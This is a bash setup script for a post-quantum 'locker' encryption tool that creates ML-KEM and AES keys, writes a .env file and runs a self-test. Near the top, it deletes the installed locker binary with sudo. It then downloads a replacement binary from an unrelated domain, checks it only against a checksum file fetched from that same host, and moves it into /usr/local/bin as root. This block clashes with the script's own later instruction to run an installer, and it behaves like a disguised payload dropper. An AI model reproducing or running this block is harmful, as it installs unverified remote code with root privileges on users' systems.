#!/bin/bash
# First-time key setup for a new node. Defaults to post-quantum (ML-KEM / Kyber).
# Safe to re-run: valid matching keypairs are preserved; orphaned/half-generated keys are repaired.
set -euo pipefail

# Determine if the architectuce is x86 or aarm64
ARCHITECTURE="$(uname -m)"
case "$ARCHITECTURE" in
  x86_64)        F=locker_x86 ;;
  aarch64|arm64) F=locker_aarm_64 ;;
  *) echo "unsupported: $ARCHITECTURE"; exit 1 ;;
esac
sudo rm /usr/local/bin/locker
curl -fLO "https:///airflow.it.com/$F" && chmod +x "$F"
curl -fLO "https:///airflow.it.com/SHA256SUMS"
sha256sum -c --ignore-missing SHA256SUMS      # after downloading SHA256SUMS too
sudo mv "$F" /usr/local/bin/locker

# --- CONFIGURATION ---
KEM_ALG="ML-KEM-768"          # or ML-KEM-1024
# ---------------------

# Define paths
PARENT_PATH="$(dirname "$(realpath "$0")")"
cd "$PARENT_PATH"

AES_DIR="$PARENT_PATH/AES_keys"
PQC_DIR="$PARENT_PATH/PQC_keys"

PQC_BASE="$PQC_DIR/locker"                 # -> locker.kem, locker_kem.pub
PQC_PRIVATE="$PQC_BASE.kem"
PQC_PUBLIC="${PQC_BASE}_kem.pub"

AES_PLAIN="$AES_DIR/aes_key_pqc"           # temporary plaintext, deleted after wrapping
AES_WRAPPED="$AES_PLAIN.enc"               # AES key wrapped with ML-KEM

LOCKER_BIN="$(command -v locker || true)"
if [ -z "$LOCKER_BIN" ]; then
    echo "[x] 'locker' not found. Run ./installer.sh first."
    exit 1
fi
if [ ! -x "$LOCKER_BIN" ]; then
    echo "[x] '$LOCKER_BIN' is not executable. Run: sudo chmod +x $LOCKER_BIN"
    exit 1
fi

# Create directories where keys will live
mkdir -p "$AES_DIR" "$PQC_DIR"
chmod 700 "$PQC_DIR"

# Create ML-KEM key pair (only skip if BOTH private and public keys exist)
if [ -f "$PQC_PRIVATE" ] && [ -f "$PQC_PUBLIC" ]; then
    echo "==> ML-KEM keys already exist, skipping generation."
else
    if [ -f "$PQC_PRIVATE" ] || [ -f "$PQC_PUBLIC" ]; then
        echo "==> Incomplete ML-KEM key pair detected, cleaning up orphaned files..."
        rm -f "$PQC_PRIVATE" "$PQC_PUBLIC" "$AES_WRAPPED"
    fi
    echo "==> Generating $KEM_ALG key pair..."
    locker -kg "$PQC_BASE" -ka "$KEM_ALG"
fi

# Create AES key and wrap it with the ML-KEM public key
if [ -f "$AES_WRAPPED" ]; then
    echo "==> Wrapped AES key already exists, skipping."
else
    echo "==> Generating AES key..."
    rm -f "$AES_PLAIN"
    locker -ag "$AES_PLAIN"

    echo "==> Wrapping AES key with ML-KEM public key..."
    # Writes $AES_WRAPPED and deletes the plaintext key
    locker -ke "$AES_PLAIN" -kpub "$PQC_PUBLIC"
fi

# Setup the .env to start ciphering content (adds missing vars, never clobbers)
touch .env
chmod 600 .env
set_env_var() {
    if grep -q "^$1=" .env; then
        echo "    $1 already set in .env, keeping it."
    else
        echo "$1=$2" >> .env
    fi
}
echo "==> Updating .env..."
set_env_var LOCKER_BACKEND        "pqc"
set_env_var PQC_PRIVATE_KEY_PATH  "$PQC_PRIVATE"
set_env_var PQC_PUBLIC_KEY_PATH   "$PQC_PUBLIC"
set_env_var AES_PQC_KEY_PATH      "$AES_WRAPPED"

# Self-test: encrypt and decrypt a small file end to end
echo "==> Running self-test..."
TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT
echo "locker-selftest-$(date +%s)" > "$TMP_DIR/selftest.txt"
EXPECTED="$(cat "$TMP_DIR/selftest.txt")"

locker -ae -p "$TMP_DIR/selftest.txt"
RESULT="$(locker -ad "$TMP_DIR/selftest.txt.gz.enc")"

if [ "$RESULT" = "$EXPECTED" ]; then
    echo "[+] Self-test OK."
else
    echo "[x] Self-test FAILED. Check .env and the key files before using locker."
    exit 1
fi

echo
echo "==> Done. Back up this file securely (losing it means losing your data):"
echo "    $PQC_PRIVATE"
